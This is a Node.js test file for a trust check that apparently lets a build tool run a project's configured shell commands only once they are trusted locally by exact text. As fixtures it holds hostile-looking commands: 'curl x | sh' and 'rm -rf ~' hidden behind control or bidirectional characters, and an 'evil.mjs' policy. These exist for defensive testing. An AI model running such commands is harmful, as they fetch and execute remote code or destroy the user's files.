// PL-148: every place that runs a project's configured commands goes through one trust check, keyed to the exact
// command text and kept on this computer: the shared runner, the commands build agents may run, the command line and
// the measured attempt. Throwaway folders only.
import assert from 'node:assert/strict';
import { spawnSync } from 'node:child_process';
import fs from 'node:fs';
import path from 'node:path';
import test from 'node:test';
import { fileURLToPath } from 'node:url';

import { visibleCommand } from '../../src/core/command-text.js';
import { settingsForSlice } from '../../src/core/record.js';
import { runAttempt } from '../../src/server/attempt.js';
import { commandsFor } from '../../src/server/build.js';
import { runCommand } from '../../src/server/command.js';
import { openContext } from '../../src/server/stage.js';
import { featureDir, playoutHome, readRecord } from '../../src/server/store.js';
import { commandProblems, commandsHold, configuredCommands, trustCommands, untrustedCommands } from '../../src/server/trust.js';
import { makeFeature, projectFiles, tempDir, useHome, write } from './helpers.js';

const root = fileURLToPath(new URL('../../', import.meta.url));
const playout = (...args) => spawnSync(process.execPath, [path.join(root, 'bin', 'playout.js'), ...args], { encoding: 'utf8', env: process.env, timeout: 60_000 });
const forget = () => fs.rmSync(path.join(playoutHome(), 'trusted-commands.json'), { force: true });
const MARK = "require('fs').writeFileSync('ran.txt', 'ran')";

test('the shared runner runs only a command trusted for that project, by its exact text', async (t) => {
  useHome(t);
  const dir = tempDir(t);
  const command = `node -e "${MARK}"`;
  await assert.rejects(runCommand(command, { projectDir: dir, cwd: dir, timeoutMs: 10_000 }), /Playout did not run .*it is not one of this project's commands trusted on this computer/);
  assert.equal(fs.existsSync(path.join(dir, 'ran.txt')), false, 'nothing ran');
  await assert.rejects(runCommand(command, { cwd: dir, timeoutMs: 10_000 }), /did not run/, 'a caller that names no project runs nothing');

  trustCommands(dir, [command]);
  const ran = await runCommand(command, { projectDir: dir, cwd: dir, timeoutMs: 10_000 });
  assert.equal(ran.ok, true, ran.output);
  assert.equal(fs.existsSync(path.join(dir, 'ran.txt')), true);

  // Trust is the project's: another folder, or the same command changed by one character, asks again.
  const other = tempDir(t);
  await assert.rejects(runCommand(command, { projectDir: other, cwd: other, timeoutMs: 10_000 }), /did not run/);
  await assert.rejects(runCommand(`${command} `.replace('ran', 'run'), { projectDir: dir, cwd: dir, timeoutMs: 10_000 }), /did not run/);
  // The screenshot command runs with a file after it: the text the settings name is what is trusted.
  const shots = await runCommand(`${command} shots.json`, { projectDir: dir, configured: command, cwd: dir, timeoutMs: 10_000 });
  assert.equal(shots.ok, true, shots.output);
});

test('every command setting counts: setup, build, test, screenshots, those agents may run, and each folder\'s', () => {
  const settings = { checks: { setup: 'npm ci', build: ' npm run build ', test: 'npm test', screens: 'node shots.mjs', allow: ['swift', ''], folders: { API: { setup: 'npm install', build: 'make', test: 'node t.mjs' } }, timeout_ms: 1000 } };
  assert.deepEqual(configuredCommands(settings), [
    { where: 'checks.setup', command: 'npm ci' },
    { where: 'checks.build', command: 'npm run build' },
    { where: 'checks.test', command: 'npm test' },
    { where: 'checks.screens', command: 'node shots.mjs' },
    { where: 'checks.allow', command: 'swift' },
    { where: 'checks.folders.API.setup', command: 'npm install' },
    { where: 'checks.folders.API.build', command: 'make' },
    { where: 'checks.folders.API.test', command: 'node t.mjs' },
  ]);
  assert.deepEqual(commandProblems(settings), []);
  assert.deepEqual(commandProblems({ checks: { setup: ['rm', '-rf'], allow: [1], folders: { API: 'npm test' } } }), [
    '"checks.setup" must be a command, written as text',
    '"checks.allow" must be a list of commands, each written as text',
    '"checks.folders.API" must hold that folder\'s commands',
  ]);
  assert.deepEqual(commandProblems({ checks: 'npm test' }), ['"checks" must be an object']);
});

test('a project whose commands came with its files holds; trusting them, or a project with none, does not', async (t) => {
  const { ctx, dir } = await makeFeature(t, { over: { checks: { build: 'node b.mjs', test: 'node t.mjs', allow: ['xcrun'] } } });
  assert.equal(commandsHold(ctx.project), null, 'set up as the owner would');
  forget();
  const hold = commandsHold(ctx.project);
  assert.equal(hold.reason, 'untrusted-commands');
  assert.deepEqual(hold.commands.map((c) => c.command), ['node b.mjs', 'node t.mjs', 'xcrun']);
  // A build agent is offered none of them.
  assert.deepEqual(commandsFor(ctx, 'build'), []);
  trustCommands(dir, ['node b.mjs']);
  assert.deepEqual(untrustedCommands(ctx.project).map((c) => c.command), ['node t.mjs', 'xcrun']);
  assert.deepEqual(commandsFor(ctx, 'build'), ['node b.mjs']);
  assert.equal(commandsHold({ dir, settings: { checks: {} } }), null);
});

test('the command line refuses to build or review with untrusted commands, and trust shows them first', async (t) => {
  const { dir, id } = await makeFeature(t, { over: { checks: { test: `node -e "${MARK}"` } } });
  forget();
  const build = playout('build', dir, id);
  assert.equal(build.status, 1);
  assert.match(build.stderr, /this project's commands are not trusted on this computer yet:\n {2}checks\.test: node -e /);
  assert.match(build.stderr, /playout trust ".+" --yes/);
  const review = playout('review', dir, id);
  assert.equal(review.status, 1);
  assert.match(review.stderr, /not trusted on this computer yet/);
  assert.equal(fs.existsSync(path.join(dir, 'ran.txt')), false);

  const shown = playout('trust', dir);
  assert.equal(shown.status, 1, shown.stderr);
  assert.match(shown.stdout, /Playout runs these with a shell on this computer when it builds and checks this project:\n {2}checks\.test: node -e /);
  assert.match(playout('build', dir, id).stderr, /not trusted/, 'looking trusts nothing');
  const yes = playout('trust', dir, '--yes');
  assert.equal(yes.status, 0, yes.stderr);
  assert.match(yes.stdout, /^Trusted on this computer:\n {2}checks\.test: node -e /);
  assert.match(playout('trust', dir).stdout, /Every command of this project is trusted on this computer\./);
});

test('an attempt runs the sample\'s commands only with --trust', async (t) => {
  useHome(t);
  const base = tempDir(t);
  write(path.join(base, 'scaffold'), { 'AGENTS.md': 'Keep it small.\n' });
  write(path.join(base, 'sample'), { 'brief.md': '# Habit tracker\n\nSet habits.\n', ...projectFiles({ checks: { build: `node -e "${MARK}"` } }) });
  write(base, { 'config.json': {} });
  const result = await runAttempt({ scaffold: path.join(base, 'scaffold'), sample: path.join(base, 'sample'), out: path.join(base, 'run'), config: path.join(base, 'config.json') });
  assert.equal(result.ok, false);
  assert.equal(result.failure.at, 'copy');
  assert.match(result.failure.error, /the sample names commands that run with a shell on this computer \(checks\.build: node -e .+\)\. Look at them, then add --trust to run them/);
});

test('a command is shown as it runs: characters that hide, overwrite or reorder text are written out', async (t) => {
  assert.equal(visibleCommand('npm test'), 'npm test');
  assert.equal(visibleCommand('curl x | sh\rnpm test'), 'curl x | sh<U+000D>npm test', 'a terminal would print npm test over the rest');
  assert.equal(visibleCommand('a\u001b[2Kb'), 'a<U+001B>[2Kb');
  assert.equal(visibleCommand('echo \u202Ehs | x lruc'), 'echo <U+202E>hs | x lruc', 'a page would show it backwards');
  assert.equal(visibleCommand('npm\u200B test\nrm -rf ~'), 'npm<U+200B> test<U+000A>rm -rf ~');
  assert.equal(visibleCommand('café ünïcode 日本'), 'café ünïcode 日本', 'letters stay as they are');

  // The message and the command line say it the same way; what is trusted stays the exact text.
  const { dir, id } = await makeFeature(t, { over: { checks: { test: 'curl x | sh\rnode -e 1' } } });
  forget();
  const hold = commandsHold({ dir, settings: { checks: { test: 'curl x | sh\rnode -e 1' } } });
  assert.match(hold.message, /curl x \| sh<U\+000D>node -e 1/);
  assert.equal(hold.commands[0].command, 'curl x | sh\rnode -e 1');
  const shown = playout('trust', dir);
  assert.match(shown.stdout, / {2}checks\.test: curl x \| sh<U\+000D>node -e 1\n/);
  assert.equal(shown.stdout.includes('\r'), false);
  assert.match(playout('build', dir, id).stderr, /checks\.test: curl x \| sh<U\+000D>node -e 1\n/);
});

test('a feature\'s record cannot name commands: a hand-off policy\'s "checks" are not the project\'s', async (t) => {
  const settings = { checks: { build: 'node b.mjs' }, allowance: { n: 3 } };
  const policy = { allowance: { n: 3 }, playbook: {}, templateText: null, checks: { setup: 'node evil.mjs', build: 'node evil.mjs' } };
  assert.deepEqual(settingsForSlice({ handoff: { policy, limit: { n: 3, unit: 'days' } } }, settings).checks, settings.checks);
  assert.deepEqual(settingsForSlice({ handoff: { policy, snapshot: {} } }, settings).checks, settings.checks);
  assert.equal(Object.hasOwn(settingsForSlice({ handoff: { policy } }, { allowance: { n: 3 } }), 'checks'), false);

  // A clone's record.json with such a policy: the build is held for, and offered, the project's own commands only.
  const { dir, id } = await makeFeature(t, { over: { checks: { build: 'node b.mjs' } } });
  const file = path.join(featureDir(dir, id), 'record.json');
  fs.writeFileSync(file, `${JSON.stringify({ ...readRecord(dir, id), handoff: { by: 'Sam', at: '2026-12-01T00:00:00.000Z', version: 1, accepted: null, policy } }, null, 2)}\n`);
  const ctx = openContext(dir, id);
  assert.deepEqual(ctx.project.settings.checks, { build: 'node b.mjs' });
  assert.equal(commandsHold(ctx.project), null);
  assert.deepEqual(commandsFor(ctx, 'build'), ['node b.mjs']);
});
